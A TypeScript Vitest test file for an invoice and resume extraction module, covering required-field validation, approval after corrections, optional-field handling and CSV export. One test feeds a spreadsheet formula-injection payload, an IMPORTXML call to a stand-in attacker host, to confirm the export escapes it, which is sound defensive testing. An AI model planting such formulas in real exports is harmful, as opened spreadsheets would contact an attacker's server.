import { describe, expect, it } from "vitest";
import {
  applyFieldCorrections,
  canApprove,
  extractionToCsv,
  normalizeExtraction,
  validateExtraction
} from "./index";

describe("document extraction validation", () => {
  it("blocks approval when required invoice fields are missing", () => {
    const extraction = normalizeExtraction({ fields: { invoiceNumber: "A-1" } }, "invoice", "test");
    const issues = validateExtraction("invoice", extraction);

    expect(canApprove("invoice", extraction)).toBe(false);
    expect(issues.some((issue) => issue.field === "total" && issue.severity === "error")).toBe(true);
  });

  it("allows approval after required fields are corrected", () => {
    const extraction = normalizeExtraction({ fields: {} }, "resume", "test");
    const corrected = applyFieldCorrections(extraction, {
      fullName: "Ada Lovelace",
      email: "ada@example.com",
      workExperience: ["Analytical Engine"],
      education: ["Mathematics"],
      skills: ["Computation"]
    });

    expect(canApprove("resume", corrected)).toBe(true);
  });

  it("protects CSV exports against spreadsheet formula injection", () => {
    const extraction = normalizeExtraction(
      {
        fields: {
          invoiceNumber: "INV-1",
          issuedAt: "2026-01-01",
          supplier: "=IMPORTXML(\"https://attacker.test\")",
          customer: "Acme",
          items: ["service"],
          total: 10,
          currency: "USD"
        }
      },
      "invoice",
      "test"
    );

    expect(extractionToCsv("invoice", extraction)).toContain("'=IMPORTXML");
  });

  it("does not report missing optional invoice fields as validation issues", () => {
    const extraction = normalizeExtraction(
      {
        fields: {
          invoiceNumber: { value: "1234567", confidence: 1, sourceText: "Receipt : 1234567" },
          issuedAt: {
            value: "0000-00-00",
            confidence: 0,
            sourceText: "DD/MM/YYYY 00:00:00",
            error: "Fecha de emision no disponible"
          },
          supplier: { value: "Lorem I.", confidence: 1, sourceText: "Manager : Lorem I." },
          customer: { value: "John Smith", confidence: 1, sourceText: "Client : John Smith" },
          items: { value: [{ description: "Lorem ipsum dolor" }], confidence: 1, sourceText: "1.Lorem ipsum dolor" },
          total: { value: 126.9, confidence: 1, sourceText: "Total: $126.90" },
          currency: { value: "USD", confidence: 1, sourceText: "$126.90" },
          dueAt: { value: null, confidence: 0, error: "Fecha de vencimiento no disponible" },
          taxId: { value: null, confidence: 0, error: "Identificacion fiscal no disponible" },
          subtotal: { value: null, confidence: 0, error: "Subtotal no disponible" },
          taxes: { value: null, confidence: 0, error: "Impuestos no disponibles" },
          paymentTerms: { value: null, confidence: 0, error: "Terminos de pago no disponibles" }
        }
      },
      "invoice",
      "test"
    );

    const issues = validateExtraction("invoice", extraction);
    expect(issues).toEqual([
      {
        field: "issuedAt",
        message: "Fecha de emision no disponible",
        severity: "error"
      }
    ]);
    expect(extraction.fields.issuedAt.value).toBeNull();
  });
});
